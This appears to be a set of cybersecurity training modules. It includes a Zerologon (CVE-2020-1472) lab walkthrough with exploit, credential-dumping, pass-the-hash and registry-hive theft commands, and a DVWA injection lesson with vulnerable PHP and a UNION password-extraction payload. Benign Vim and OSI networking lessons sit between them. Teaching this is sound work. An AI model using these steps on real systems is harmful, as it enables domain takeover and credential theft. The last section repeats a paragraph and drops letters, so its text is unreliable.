Building on previous work (CVE-2019-1424 - CVSS 8.1), Tom Tervoort at Secura discovered an extremely severe vulnerability in a core service of Windows Server. This vulnerability allows an attacker to reliably obtain Domain Administrator credentials from any Domain Controller they can send network traffic to. Because of the criticality of the service attacked (Netlogon) and of the server it resides on (Domain Controller), this vulnerability is extremely difficult to mitigate through any other means than applying the now-available patch.

Soon after the release of Secura's detailed whitepaper (concurrent with Microsoft's release of patches), proof of concept code was broadly distributed which allows this vulnerability to be reliably exploited.

CVSS Base Score: 10.0
CVSS Vector: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
Attack Vector: Network
Attack Complexity: Low
Privileges Required: None
User Interaction: None
Scope: Changed
Confidentiality Impact: High
Integrity Impact: High
Availability Impact: High

Lab info:
Domain Controller NetBIOS name: DC
Domain Name: Contoso.Azure
Domain Controller IP: 192.168.0.4
Domain Controller Administrator user: ContosoAdmin

https://www.secura.com/blog/zero-logon
https://github.com/dirkjanm/CVE-2020-1472

Zerologon Exploit
Background information
Affected Services
This vulnerability impacts the Netlogon service on a Domain Controller. It allows an attacker to gain access to a Domain Administrator account.

Domain Controller
A Domain Controller is a Windows server responsible for maintaining information about shared resources on a Windows-based network. It is responsible for maintaining network user accounts. These accounts allow users to log in on other machines on the same network.

Domain Administrator
A Domain Administrator is a user account that has privileges to modify information concerning other user accounts as well as network information on a Domain Controller. A Domain Administrator is usually also a Local Administrator on all computers connected to the domain. In most instances, a Domain Administrator has full access to all machines joined to the domain.

Netlogon
Netlogon is a service that runs on the Domain Controller. This service is responsible for authenticating user logins — effectively verifying the user is who they claim to be. As this function is one of the core functions of a Domain Controller, the Netlogon service cannot be stopped or firewalled off from networks of domain-joined computers.

Vulnerability and Exploitation
The Netlogon RPC service, used for computer and user authentication in Windows, also allows a computer to update its computer password within the domain. For a number of historical reasons, this service does not use standard authentication protocols to authenticate the computer. The vulnerability exists within the non-standard method used to authenticate.

You can read more about it in the CVE-2020-1472 Zerologon Vulnerability Walkthrough theory module that goes in-depth on this exploit.

Let's begin
You are logged into a Kali Linux machine with Undercover Mode enabled.

To begin, you need to activate the impacket virtual environment.
Change the directory to ~/impacket and activate the impacket virtual environment: source impacket/bin/activate.

Now you are ready to run the exploit.
Change Directory to examples/CVE-2020-1472 where you'll find cve-2020-1472-exploit.py To run the exploit execute it as shown here:

./cve-2020-1472-exploit.py -n <NetBIOS computer name> -t <IP address>
You will get a success note and a question asking you whether you want to continue and exploit the Zerologon vulnerability. As a curious person, you choose 'y' (yes) to continue and exploit.


Further Exploit the Server
After you have successfully set the DC account password to an empty string, you can continue to dump the credentials.
To do that, you need to use secretsdump.py. Example: secretsdump.py -no-pass -just-dc <Domain/NETBIOS_NAME\$@IP>

Now that you have the hashes, find the hash for ContosoAdmin:500 account and log in to the server:
Example: wmiexec.py -hashes <hash> <Domain/UserAccount@IP>

And just to verify that you have access to Active Directory you disable the Lana Banana user account.
While in DC command prompt execute: net user Lana /active:no


Restore Password
You need to restore the DC password in order for it to continue functioning properly.
Copy and paste the following code block into the Command Prompt window. This will first save SAM hives to the Domain Controller, then copy the hives to KALI and then delete them from Domain Controller.

reg save HKLM\SYSTEM system.save
reg save HKLM\SAM sam.save
reg save HKLM\SECURITY security.save
get system.save
get sam.save
get security.save
del /f system.save
del /f sam.save
del /f security.save
You now have the files needed to restore the password in your Kali.
Exit command prompt by typing Exit and hitting enter. This will throw you back into Kali shell.

While back in the shell, execute the following to parse the sam files:
secretsdump.py -sam sam.save -system system.save -security security.save LOCAL

As a final step, find the "$MACHINE.ACC:plain_password_hex" account hash and run:
reinstall_original_pw.py <DC_NETBIOS_NAME> <DC_IP_ADDR> <ORIG_NT_HASH>

Note: It may take more than one run of reinstall_original_pw.py to restore the password.

### Introduction to Injection Attacks

Injection attacks are class of web attacks where something unexpected is passed as an input to a web processor. This module explores the concept and some of the mitigation techniques at a high level.

LEARNING OUTCOMES

Know about Command Injection
Understands Command Injection
Knows about Command Injection
Understands SQL Injection

You have probably heard about various kinds of "injection attacks" at some point. This module will give a hands-on introduction to two common types, command injection and SQL injection.

Dynamic Web Content
Before looking at how web functions can be abused, take a moment to make sure you are familiar with how they are typically used

How does it work?
Nearly all web pages are dynamic with some kind of web framework executing on the server based on numerous variables like user profile, output from other systems and input from the user. Similar to other programming languages, these functions can take input and then produce output which can be included in the HTML sent to the client's browser.

It is important to note that the dynamic web code, like ASP.NET or PHP, executes fully in the context of the web server and only the resulting HTML is seen by the client. The DVWA for this module allows you to see what code is running on the server for training purposes.

The code for these languages follows many of the normal constructs for programming where functions can be called with one or more argument variables that adjust exactly what they do.

function(argument)
Oftentimes (especially with web content), the argument will be a string encapsulated with ' or ". Here is an example of "string argument" being passed to a function.

function("string argument")

DVWA - https://dvwa.co.uk/

User input functions
Web applications often take input from users to provide some useful function. The DVWA provides a basic interface for you to ping a system from the server. This is a simple method to see if a remote system is online and the latency of your communications to it.

Command Execution Source
Looking at the source code for the command injection page shows what is going on when you click the Submit button. Here are the three most important lines:

$target = $_REQUEST[ 'ip' ];
$cmd = shell_exec( 'ping -c 4 ' . $target );
echo '<pre>'.$cmd.'</pre>';
The value of the ip field is formatted and passed to a function called shell_exec and the output from that command is returned as part of the HTML encapsulated in <pre> tags.

SQL Input
Similar to dynamic command execution, websites often want to run queries against databases that are determined at page load time and thus must be executed based on variables.

The source code shows what is happening after you hit submit. Here are the key lines:
```php
    // Get input
    $id = $_REQUEST[ 'id' ];
    // Check database
    $query  = "SELECT first_name, last_name FROM users WHERE user_id = '$id';";
    $result = mysqli_query($GLOBALS["___mysqli_ston"],  $query ) 
       or die( '<pre>' . ((is_object($GLOBALS["___mysqli_ston"])) ? mysqli_error($GLOBALS["___mysqli_ston"]) : (($___mysqli_res = mysqli_connect_error()) ? $___mysqli_res : false)) . '</pre>' );
```

Similar to command injection, the user input from the id field is being passed to an internal function, this time mysqli_query. After this, the results are being parsed and formatted to display as part of the web page.

Shell Command Injection
Now that you understand what is happening with common dynamic web functions, what happens if you send them something unexpected?

Multiple Shell Commands
Previously, ping -c 4 192.168.6.2 was sent to the shell_exec function by entering "192.168.6.2" in the input box. You can't trivially change the command being run because whatever you type is always prepended with ping -c 4 , so entering something like "turtles" as the IP address will simply result in the ping command failing with an invalid IP address.

However, shell_exec runs the command in the default shell interpreter of the OS (/bin/sh on Linux and cmd.exe on Windows) which means that you can use features of these shells to execute other commands. In this module, the target system is running on Linux, and thus the shell supports using ; to combine multiple commands.

Common Injection Objectives
With this information, you now can execute arbitrary commands in the context of the web application. If the system is properly set up, this process will have very limited privileges preventing you from trivially taking over the whole system, but you can now find out more information about the system itself, potentially leading to privilege escalation attacks or more likely use the system as a relay to connect to other systems behind a firewall.

Defenses
The main form of defense against injection attacks is validation of input. With the previous example you might think we can simply block ; characters which would indeed block the specific method used, but that isn't the only method to achieve command injection.

A better approach is to make sure that the input the user types is itself validly formatted according to what you expect. This is an example of such a validation function that looks at the user's input and verifies it is a valid IPv4 address.
```php
$target = $_REQUEST["ip"];
$octet = explode(".", $target); // Split the IP into 4 octects
// Only execute IF each octet is an integer and there are exactly 4 of them
if ((is_numeric($octet[0])) && (is_numeric($octet[1])) && (is_numeric($octet[2])) && (is_numeric($octet[3])) && (sizeof($octet) == 4)  ) {
  // If the check passed, reassemble the IP address and execute
  $target = $octet[0].'.'.$octet[1].'.'.$octet[2].'.'.$octet[3];
  $cmd = shell_exec( 'ping  -c 3 ' . $target );
}
```
Can you determine a way to bypass the above function?


SQL Injection
Next, compare and contrast SQL injection with what you now know about command injection.

Altering the Input
Previously you saw that you have control over the $id variable in this string which ends up being passed to the database:

SELECT first_name, last_name FROM users WHERE user_id = '$id'
Again, anything we enter will be prepended by everything up to the first ' but this still gives opportunities to modify the SQL string to do things that likely violate security boundaries, in particular the WHERE filter for this example.

The following SQL query string adds some boolean logic to effectively remove the WHERE filter since '1' = '1' will always be true.

SELECT first_name, last_name FROM users WHERE user_id = '2' OR '1' = '1'

Common SQL Injection Objectives
Common objectives of SQL injection are

Extracting entire database contents
Authentication bypass
Altering database contents
Arbitrary code execution is possible in some cases, but it requires the static portion of the query to have very specific contents. In most cases, achieving authentication bypass or dumping credentials from all users (including application admins) is enough of a goal by itself and enables further compromises.

In the previous example, you manipulated the WHERE statement to print all rows from the database, but it still only selected the first and last names for each user because of the first part of the query. Using the UNION operator in SQL, you can append multiple searches together similar to using the ; for command injection and then retrieve any data from the database.

SELECT first_name, last_name FROM users WHERE user_id = '%' AND 1=0 UNION SELECT null, concat(first_name,0x2c,last_name,0x2c,user,0x2c,password) FROM users #';
Note that UNION requires both queries to return the same number of columns so concatenation is usually needed to match the first part of the query. There also would need to be some exploration of the database to determine the exact names of the various fields.

Possible Defenses
Similar to command injection attacks, web programming languages have a variety of functions available to validate user input and make sure nothing nefarious is happening. However, the best defense is to use a prepared statement where the options are chosen by but not derived from the user input. This ensures that only certain types of data can be passed in and interpreted by the query processor and eliminates the possibility of injection.

If you must take user elements, here is an example where the mysql_real_escape_string function will remove characters like ' from the user input to make sure extra query elements aren't being passed in. Defenses like this are not perfect!
```php
$id = $_GET['id'];
$id = stripslashes($id);
$id = mysql_real_escape_string($id);
    if (is_numeric($id)){
        $getid = "SELECT first_name, last_name FROM users WHERE user_id = '$id'";
    ...
```
Depending on your web programming language, similar functions will be available.

Which of the following best describes the common vulnerability of injection seen in this module?

 Data from a user interpreted as code. [x]
 User able to execute commands.
 Bad coding practices.

### Vim Usage: Beginner

It's no secret that Vim has a steep learning curve, so why would you choose it over something simple and basic, like Nano? The reason is that once you start to overcome that curve, you will find that Vim is incredibly powerful and easy to use.

This module will take you through the very basics of Vim. By the end of the module you will be able to use Vim to do basic text editing.

Whenever you're editing files from the terminal, you can choose from a range of text editors: Vim, Nano, Pico, Emacs, etc. It's no secret that Vim has a steep learning curve, so why would you choose it over something simple and basic, like Nano? The reason is that once you start to overcome that curve, you will find that Vim is incredibly powerful and easy to use.

Additionally, you will find that the navigation keybinds you learn to use in Vim, also work in a surprisingly large number of other tools, from command-line programs, such as less and journalctl, to browser navigation tools, such as Vimium, to window managers, such as i3. By learning these shortcuts, you will unlock a whole new world of fast and convenient navigation.

So, without further ado, let's get you over that curve by starting with the basics of file editing.

Your First File
Funnily enough, probably the number one question that is asked about Vim is "How do I get out of this thing?" In this objective, you will learn how to open and exit Vim, and how to do so with or without saving the changes to the file.

To open up a new file named first.txt in vim, simply enter the command:

vim first.txt
Since the file is new and hasn't been saved, it doesn't exist on the hard drive yet.

Note: Instead, there is a file called .first.txt.swp. This is a temporary file that is created when you enter Vim and deleted when you exit Vim. However, if your connection drops or you are in any other way kicked out of Vim without saving, the temporary file is not deleted. That way, your work isn't lost, and Vim will ask you if it should be restored the next time you edit the file.

To save the file to the hard drive, you can type the command :w (write) and press Enter in Vim. You will get a message at the bottom notifying you that the file has been written.

Then, to exit Vim, type the command :q (quit). And that's it! You have written your first file using Vim!

A helpful tip — most commands can be combined in Vim. It's one reason why it's so powerful. In the future, you may simply type :wq to combine the :w and :q commands.

Vim will not let you exit if you have unsaved changes. If you wish to exit anyway, you can force Vim to quit using the command :q!. Similarly, if the file's permissions are read-only and you want to force Vim to write to it anyway, then :w! will do that for you.

Basic Editing
Now that you know how to enter and leave, how about actually doing some editing with your text editor, eh?

You've been given a sample file to edit, at /home/student/samples/math.txt. Open it up with Vim. You will find a math puzzle there, though not a very difficult one. Your goal is to replace the ? symbols with the correct numbers, so that the equation is correct.

To accomplish this goal, you will need to be able to do two things:

Navigate the file
Edit the file
If you mess anything up, then no worries! Backups of the samples are at /var/backups/samples. Just copy the backup to /home/student/samples/ and try again.

Navigating
The most basic navigation keys in Vim are:

h: Left
j: Down
k: Up
l: Right
Now, it's true, the layout of these keys is different from the layout of the arrow keys you're used to. And it's true, it may seem alien at first. But I promise you, with just a little bit of practice and patience, this layout will become familiar and easy to use.

"But why not just use the arrow keys?", you might be asking. Well, that's because there is a significant benefit to not using them. The hjkl keys are much closer to the center of the keyboard and therefore much faster to use. You will be using these basic navigation keys constantly, so it would be a great hassle to move your hand to the arrow keys every time.

Try navigating around in the file a bit. Just remember — you don't have to memorize the keys, you just have to use them until they become ingrained in your muscle memory.

Editing
Next up, it's time to put your navigation skills to use by combining them with insert mode.

So far, you have been using Vim in normal mode for navigating, saving and quitting the program. If you want to type text, however, you must enter insert mode. You can do this by pressing the i key.

In insert mode, you can type text like you do normally. Once you're done making your desired changes, you can exit insert mode using the ESC key, and navigate to a different place you wish to edit.

"But why would I exit insert mode to navigate to a different place? I can navigate in insert mode using the arrow keys!" Well, you're correct that right now, that may seem faster. However, once you've advanced further in this Vim series, you'll be zooming around in the text editor at lightning speeds. To use the more advanced navigation and editing shortcuts you have to be in normal mode, so it's good to get into the habit of switching back to normal mode after each change.

To complete this objective, you have to edit the math.txt file and replace the ? symbols with the correct number, so that each equation is correct.

To accomplish this, use the previously learned hjkl navigation keys, insert mode and the following shortcuts:

i: Stands for "insert". Enter insert mode at the current cursor position.
a: Stands for "append". Enter insert mode after the current cursor position.

Deleting
Now that you have basic typing and navigation skills, it's time to add some basic larger-scale editing skills to the mix, such as bulk deleting and copy-pasting. To that end, you will learn how to use the visual mode.

Visual mode can be entered by typing the v command in normal mode. It allows you to highlight text. You can still use all the navigation shortcuts in visual mode, such as hjkl.

One of the common uses of visual mode is to highlight and delete text. Pressing the d key will delete all the highlighted text and send you back to normal mode.

In the samples directory there is a file calleddelete.txt. Edit the file to remove all the text blocks that consist of the word "delete". Don't delete anything else.

To make this process a bit quicker, you might benefit from knowing some more navigation commands:

$: Go the the end of the current line. If you know regex, this should be easy to remember. $ is the symbol for the end of the line in regex, too!
0: Go to the beginning of the current line. The ^ symbol works too (just like in regex), but typing 0 is quicker, so that's what most people use.
You can use these commands in both normal mode and visual mode. Try to use them during the next exercise, they're some of the most useful navigation commands you'll learn!

Copy and Paste
Only one more skill to go in this module, and that is copy-pasting. Since you already know how to delete, this should be relatively easy. Highlight some text. Then, instead of using the d command to delete, use the y (yank) command to copy text to the Vim clipboard. Then you can use the p command to paste text from the clipboard.

Note: Vim clipboard is separate from your system clipboard. If you want to paste text from your system clipboard into Vim, you must enter insert mode and press CTRL+SHIFT+v.

Additionally, we didn't mention in the previous objective that the d command also puts the deleted text onto the Vim clipboard. Therefore, you can use the d command to cut text.

You have another file, copy.txt, in which you must copy and cut text according to the instructions. Each instruction starts with a # symbol. You must copy the sections that consist of the word "copy" and cut the sections that consist of the word "cut". You must paste the sections below according to the instructions.

### Introduction to OSI Networking Model

The Open Systems Interconnection (OSI) model is a conceptual framework used to describe and standardize the communication functions of a networking system.

In this introductory module, you will learn all about it and familiarize yourself with the foundations of networking.

Understand the OSI Model and Its Seven Layers
First, take a look at a brief overview about networks in general.

Introduction
Networks play a crucial role in our lives. Nowadays, it is impossible to imagine a world without social media, traffic apps, online games, cell phones — and without the Internet in general. All these technologies are built on a solid basis of computer and data networks.

In its most basic definition, a network is a connection of various elements. When talking about data networks, those connected elements are computers.

Let's first start with the definition of a computer and why it is important. A computer is a system that processes data, receives instructions, and presents results. A computer has three main parts:

CPU: the processor. This is where all the calculations and operations are performed.
I/O: inputs and outputs. For example, a keyboard, screen, network interface cards, USB ports, touch screen, speakers, remote control, etc.
Memory: memory relates to any kind of storage. When talking about memory, we refer to storage in all the forms we know. For example, SD cards, solid-state drives, hard disks, RAM, or internal CPU registers.
Now that all the definitions are clear, we can say that a computer is a system that processes data, receives instructions, presents results, and stores the information. It can show images or videos; control an engine; route traffic on the Internet; protect networks and applications; and serves to search a website. In short, it can do all the things that we are taking for granted today.

Going back to a computer network, it is possible to say that the connection of all these computers is performed by different appliances (that are actually also computers). Computers that connect to the network, that is clients and servers, are called End Devices. The End Devices actually connect to the network through its NIC (Network Interface Card). The computers that interconnect the End Devices are called Intermediate Devices. All of these nodes interact with each other following rules, protocols, and a reference model. This is where the OSI model comes into play.

Seven layers to rule the communications
OSI model is an approach that aims to classify all the protocols and technologies used in Data and Computer Networks in seven layers. This approach facilitates the communication process, standardization of technologies, and the study of networking protocols.

When talking about the OSI model, there are a few definitions that need to be clear:

Source: the sender of the communication.
Destination: the receiver of the communication.
Channel: the medium of the communication.
A computer network or telecommunication system is not different from human communication. When two people talk, they follow some rules. They have to use a common language, make eye contact, wait for their turns, speak clearly, and in case the message is not understood, ask for a repetition. In this communication, it is also possible to identify some main elements:

Message: the idea that is going to be communicated.
Speaker: the person who speaks and transmits the message.
Listener: the person who listens and hopefully understands the message.
Transmission media: the channel that is used to transmit the message. In this particular case, the air.
In a telecommunications scenario, there is a sender (source), a receiver (destination), a message, and some kind of a transmission media.

The rules in telecommunications are the protocols. The protocols set the behaviors of transmissions, control the amount of data sent, translate domain names into IP addresses, and so on. There are several protocols for each phase from the transmission to the reception and data processing. During this trip, data is adapted and transformed.

The OSI model classifies these protocols for each layer. This is one of the functions of the layered approach. The OSI model is divided into seven layers.

7 Application - Services: HTTP, DNS, SMTP, IMAP and User Application
6 Presentation - Formats, Compressing, Encrypting
5 Session - Dialogs between client & server, Remote Procedure Call

4 Transport - TCP, UDP, Ports, Segments, Applications & Multiplexing
3 Network - IP addressing, Packets and Routing.
2 Data Link - Physical addressing (MAC), Frames and Switching
1 Physical - Communication media: Copper, Fiber, Wireless

Physical: layer for different kinds of transmission media. The protocols inside this layer are related to cables, connectors, and signals.
Data Link: layer where the MAC addressing takes place.
Network: this layer is related to IP addresses and routing.
Transport: this layer is in charge of applications multiplexing, flow control, and error recovery.
Session: layer for data exchange; also provides some services to the upper layers.
Presentation: layer for data formatting.
Application: this layer provides a user interface. It is where the applications originate data to be transmitted.

Describe the Functions of Every Layer
Let's take a look at each layer. The main idea that summarizes the communication process is encapsulation and de-encapsulation. When data, in the sender, is going to be sent, the operating system starts to process and encapsulate the information. This information, at every layer, receives a different name that is going to be defined in the following Steps. The generic name of this piece of information is PDU: Protocol Data Unit.

Physical Layer
The physical layer is related to hardware, connectors, cabling, electrical signals, electromagnetic signals, and everything else that's linked to the communications media.

Before any data is transmitted, there should be a physical channel between the source and the destination. It is not possible to transmit anything without a copper or fiber cable. When talking about wireless communications, the physical media is already present (the air all around us).

This layer has standards from the following organizations: ISO, EIA/TIA, ITU-T, ANSI, IEEE. In the physical layer, it is possible to distinguish three types of communications media: air, fiber, and copper.

Air: used by WiFi and wireless standards. Air is used by electromagnetic signals, leveraging microwave frequencies to cover wide areas, where copper cabling is normally more expensive. Some well-deployed technologies are Bluetooth, cellular 4G, and WiFi. There have been several new technologies surrounding WiFi during the last years. The last generation of WiFi is WiFi6, capable of around 9 Gbps in wireless speed. The following table summarizes the WiFi generations and their characteristics.

| Generation| 1| 2| 3| 4| 5| 6|
| IEEE Standard| 802.11b| 802.11a| 802.11g| 802.11n| 802.11ac| 802.11ax|
| Year Released| 1999| 1999| 2003| 2009| 2014| 2019|
| Frequency| 2.4 GHz| 5 GHz| 2.4 GHz| 2.4 GHz & 5GHz|  2.4 GHz & 5GHz|  2.4 GHz & 5GHz|
| Max Data Rate| 11 Mbps| 54 Mbps| 54 Mbps| 600 Mbps| 6.9 Gbps| 9.6 Gbps|

Fiber: the fastest and most reliable communications media. It uses light pulses to transmit data. It is used for backbone long-distance connections and high-capacity links. Because of its capacity and immunity to radiofrequency and electromagnetic noise, it is normally more expensive than copper, although these costs are going down. Some use examples are enterprise networks, fiber connection to personal houses, long haul networks, and submarine cable networks. In long-haul fiber, single-mode fiber is used. In LAN environments, the preferred technology is multi-mode. There are four main types of connectors:
SC, FC, LC, ST

Copper: the most used media. The transmission signals are electrical. It is widely deployed in corporate scenarios, it is found in LAN (Local Area Network) and WAN (Wide Area Networks) deployments. Examples include UTP cables and RJ-45 connectors. Cables can be either coaxial or twisted pair cables. There are two types of UTP patch cords, based on the color-coding in the connector. The color-coding is TIA/EIA 568-A and TIA/EIA 568-B.

When the cable has two ends with the same color-coding, the cable type is called direct. On the other hand, when it has two different types on both ends, we are talking about a cross-over cable.

Depending on the technology and transmission media, different signal treatment is used. When the encapsulated PDU (protocol data unit) (the frame) is received from the data link layer, it has to be inserted onto the media. This frame is converted into electrical signals, light pulses, or radio waves. It could be coded or modulated.

Data Link Layer
The data link layer is the layer that controls the communications between end devices. It permits upper-layer protocols to access physical media (copper, optical fiber, or air) and also performs some basic error detection.

This layer is divided into two sub-layers: Logical Link Control (LLC) and Media Access Control (MAC).

LLC: enables the communication between apps from the upper layers and the computer's NIC.
MAC: is in charge of data encapsulation, and as its name states, media access control.

| Network| Network Layer Protocol|
| Data Link - LLC Sub Layer| LLC Sublayer (IEEE 802.2)|
| Data Link - MAC Sub Layer| Ethernet(IEEE 802.3), Ethernet(IEEE 802.11), WPAN(IEEE 802.15)|
| Physical| Ethernet Standards: Ethernet (Fast, Gigabit), WLAN standards: WiFi (1,2,3,4,5), WPAN standards: Bluetooth, RFID etc|

The data link layer is responsible for data encapsulation as frames. When the PDU is received from the upper layers (PDU in the network layer is called a packet), the PDU needs to be sent onto the media. Before that can occur, the data link layer adds a header with valuable information. This header contains two MAC addresses, one is for the sender and the other for the recipient.

This layer can encapsulate many layer 2 protocols. The main idea is that TCP/IP could be sent through various kinds of media. All these different media and technologies allow the use of different kinds of encapsulations in layer 2. Thus, satellite links do not use MAC addresses. Point-to-point WAN links use their own layer 2 protocols and data link addressing scheme. MAC addresses are found only in Ethernet.

When one host needs to transmit to another host, the source has the receiver's IP address. To transmit, the source needs to know the receiver's MAC address as well, so the Address Resolution Protocol (ARP) is used. Using broadcast, ARP searches for the receiver's MAC address and records the relationship between the IP and MAC in the ARP table inside the operating system of the sender.

MAC addresses are processed and utilized by switches. There is a MAC address table inside every switch. Inside this table, every port is associated with a MAC address if it is connected to a single host, or a group of various MAC addresses when connected to another switch.

The MAC address is formed by two parts:

OUI| VENDOR = 00:00:00 | 00:00:00 - 24 bit number or three octets


Here, OUI stands for the vendor ID. For example, for NICs built by Broadcom, there are some groups of OUIs. The other part of the address, VENDOR ASSIGNED, is given by the vendor to identify all NICs they assemble.

Network Layer
The network layer is responsible for IP addressing. An IP address is like a postal address. Whenever you are writing a letter, it is important to add the destination address. Every detail has to be correct, from the country to the apartment number. When the letter travels across various checkpoints to its destination, a routine check is made to make sure that the address is complete and valid, and that the envelope is intact and its contents safe. The same happens to a packet traveling through layer 3 (PDU is called a packet in this layer). This packet encapsulates one of the many applications of upper layers, but layer 3 is in charge of guaranteeing that this packet reaches its destination.

The main parts are the source address and the destination address that show respectively the addresses of the source and destination hosts.

An IP address can be classified in many ways. One of the most common distinctions is between public and private IPs. When the Internet started gaining popularity in the 1990s, there were not enough available IP addresses. Thus, there was a need for a new addressing scheme. Years later, IPv6 started to see action (the original IPv4 was not enough). But before that, Network Address Translation (NAT) was used to save IP addresses. The main concept is that every IP address is routable across the Internet. Every single IP address could be used only once and was lost after that. To tackle this issue, an IP plan was created. With this approach, a special set of IP addresses can be assigned inside every LAN and the same addresses can be used in other places. For example, my laptop's IP could be 192.168.1.10 in my home LAN and my brother could have the same IP for his tablet in his office.

The following IP addresses ranges can be used in private networks:

Thus we can say that every IP that is not in this group is public.

Another important idea concerns the parts of an IP address, and how it relates to its netmask. An IPv4 address is a group of 4 octets. Each octet is formed by 8 bits. The netmask is grouped similarly. E.g., given an IP address and a netmask, it is possible to write them in binary:

192.168.1.10   = 11000000.10101000.00000001.00001010

255.255.255.0  = 11111111.11111111.11111111.00000000

To know the network address of 192.168.1.10, you just have to perform a LOGICAL AND between the host IP and its netmask. Following the example, it is possible to say that the network address, also referred to as the subnet, is:

192.168.1.0    = 110000000.10101000.00000001.00000000

Transport Layer

The transport layer is responsible for the logical communication between the applications of clients and servers. It could be said that the transport layer is the link between the low-level layers and the application layers. Imagine you are on a plane and every group of seats represents the packets of a given application. There is group A, group B, group C, and group D. Every group is related to a different application, but they are all traveling together in the same plane (in our case, the same physical media). If every group stands for a specific application, then every person in this group stands for an IP packet that shares the media with many others. We use several applications, video, and regular chat, web browsing, etc., and all of them travel across the same communication media. Thanks to layer 4, our operating system can differentiate between the packets and connect them to correct applications.

The Transport Control Protocol (TCP) is one of the protocols of the transport layer. It is used when data needs a reliable way to be transmitted. Every HTTP site, financial transaction, e-mail sent, etc, relies on TCP. The TCP structure is quite complex. Source port and destination port identify the application, while the sequence number and acknowledgment number are ways to control the transmission and the order of the packets. The window is related to the amount of data transmitted, and the control bits handle the way sessions are started and closed.

Some applications that use TCP are HTTP, SMTP, IMAP, FTP, SSH.

The other protocol used in the transport layer is the User Datagram Protocol (UDP). It is useful when it is necessary to pass data that is susceptible to any retransmission or delay. In these scenarios, it is important to send a continuous stream without any retransmissions, but some errors or packet losses are acceptable. Examples of these implementations are audio and video streaming. As it is shown in the following image, the UDP header is much simpler than TCP. The most relevant fields are the source and the destination port.

Common applications that use UDP are DNS, TFTP, and SNMP.

When it comes to the data link layer, we talk about MAC addresses. When talking about the network layer, the focus is on the IP addresses. But when discussing the transport layer, we talk about ports. Ports are identifiers. These identifiers are formed by 16 bits. There are TCP and UDP ports that are in some way established for most of the applications. You'll find the list of most common applications and their ports [here](https://en.wikipedia.org/wiki/List_of_TCP_and_UDP_port_numbers).

It is very important to know that there is an association called a socket between the IP address and the port. There is one socket on the client-side, originating the communication, and one socket on the server-side. The source port is related to the originating application of the client. Each socket is bound to a port number so that the TCP layer could identify the correct application and send the data to the right place. There is a classification for the range of ports and there is a fixed group for source ports. The client's source ports are always assigned inside this group. This group is called the Private or Dynamic ports range.

|Port Ranges| Category|
|0 - 1023| Well-Known Ports|
|1024 - 49151| Registered Ports|
|49152 - 65535| Private/Dynamic Ports|

Session Layer
The session layer is responsible for creating and maintaining dialogs between the client and server applications. This layer handles data exchange and is in charge of initiating dialogues and keeping them active. It also deals with resetting sessions and is responsible for their checkpoints and recovery.

A Remote Procedure Call (RPC) is an implementation of the session layer. This is where the session layer is often implemented.

Presentation Layer
The presentation layer has three main functions:

Formatting data in the source host in order to present this data to the destination host. This guarantees compatibility.
Compressing data that is later going to be decompressed by the destination host.
Encrypting and decrypting data.
The presentation layer formats data for the application layer. It is also responsible for file standards. When talking about the presentation layer, we can think about file formats like MPEG, GIF, JPEG, PNG, etc.

Application Layer
The application layer is the top layer of the OSI model. This layer is often compared to the TCP/IP model, which groups the session, presentation, and application from OSI and treats them as one big layer. This is also called application, but from the TCP/IP perspective. This approach tries to demonstrate how closely related the top application layers are, and how they interact. You'll also see how they are implemented in computer programs and operating systems. The rest of the layers provide the application layer with their services (IP addressing, congestion control, applications multiplexing, etc).

Before going into detail, it is important to notice how hosts are connected in a network. We already described IP addressing, and source and destination ports. Usually, destination ports are mapped to well-known ports and applications. These applications, like web servers, on the destination side, are running on servers, and the applications that run on clients are the ones familiar to everyone, like web browsers, instant messaging, video and audio streaming, etc. Thus it could be said that there are server-side and client-side applications.

Common Application Layer Protocols
The application layer protocols are constantly evolving. Continuously, new features of protection mechanisms are added. These are the most common application layer protocols.

DHCP
Dynamic Host Configuration Protocol (DHCP) is in charge of configuring any host with an IP address, subnet mask, and other optional settings, without the intervention of a person. This is how a host normally obtains an IP address in a network. When one connects to a network, the host automatically searches, requests, and obtains its IP address. It can be divided into four phases:

1. DHCPDISCOVER: the client sends a broadcast searching for a DHCP server.
2. DHCPOFFER: the server receives the request and sends a lease offer to the client.
3. DHCPREQUEST: the client sends a message to the server, formally requesting the resources.
4. DHCPACK: the server confirms that the resources have been allocated.

DNS
Domain Name System (DNS) is a common naming system for anything Internet-related. Domain names allow us to easily remember and type internet addresses. At the beginning of the Internet era, one had to enter IP addresses to navigate on the Internet. Nowadays, the DNS service converts the domain names into IP addresses without human intervention. This happens internally in the operating system when it asks its DNS server for an IP address, and this server asks another server, and so on. This process is repetitive and is organized in a hierarchy.

HTTP
Hypertext Transfer Protocol (HTTP) is the protocol behind web applications. When a client opens a web browser and enters an URL or an IP address, it establishes a connection to a web server. The server is prepared with a web service, normally listening on port 80 or 443. The browser understands the parts of an URL address.

After the browser interprets the address, it asks the operating system to connect to the server. The operating system uses the DNS protocol to search for the IP address of the URL address. When the IP is known, the client starts an HTTP request to the server through a GET request. Responding to the request, the server sends the necessary resources to render the application page such as HTML markup, javascript code, and images. Finally, the web browser deciphers the HTML code that was sent to it and adapts the page for the browser window.

An HTTP message has two parts: the header and the *'body**. These messages can go both ways, either as requests from clients to servers, or responses from servers to clients.

In HTTP, there are three common types of messages:

GET: used for requesting data (HTML pages). This is the most used method, but it should only be used for requesting data, not modifying it. As this request can be cached and remain in the browser, it is not advisable to use it with sensitive information.

POST: used for sending data or for creating/updating a resource. Unlike the GET requests, the POST requests are never cached nor bookmarked and they don't remain in the browser history. The data is stored in the body of the HTTP message. POST generates new child resources with every request — it does not overwrite the resource but generates a new one.

PUT: also used for sending data to a server or for creating/updating a resource, but there are some important differences. It always generates a new resource on the server-side, replacing whatever was there beforehand. Thus, it is possible to create or overwrite a resource in a known URL.


### Command Injection: Find & Exploit (PHP)

Executing a Command Injection attack simply means running a system command on someone's server through a web application. Executing the command is, of course, the easy part, the hard part is finding and exploiting the vulnerable crack in the system which could be anything from an insecure form field on a web page to an open port in the network interface.

In this module, you will learn how to find and exploit a command injection vulnerability.

LEARNING OUTCOMES

Learner finds a command injection vulnerability on a website.
Learner exploits a command injection vulnerability on the website.

https://badcyber.com/new-mirai-attack-vector-bot-exploits-a-recently-discovered-router-vulnerability/

Executing a Command Injection attack simply means running a system command on someones server through a web application. Executing the command is of course the easy part, the hard part is finding and exploiting the vulnerable crack in the system which could be anything from an insecure form eld on a web page to an open port in the network interface.
This is in fact the first reason why you should always set up your server with multiple user accounts, so different processes that don’t need access to each others less and even if your application is vulnerable, no exploit can do serious harm. A web application especially should never have root permissions.
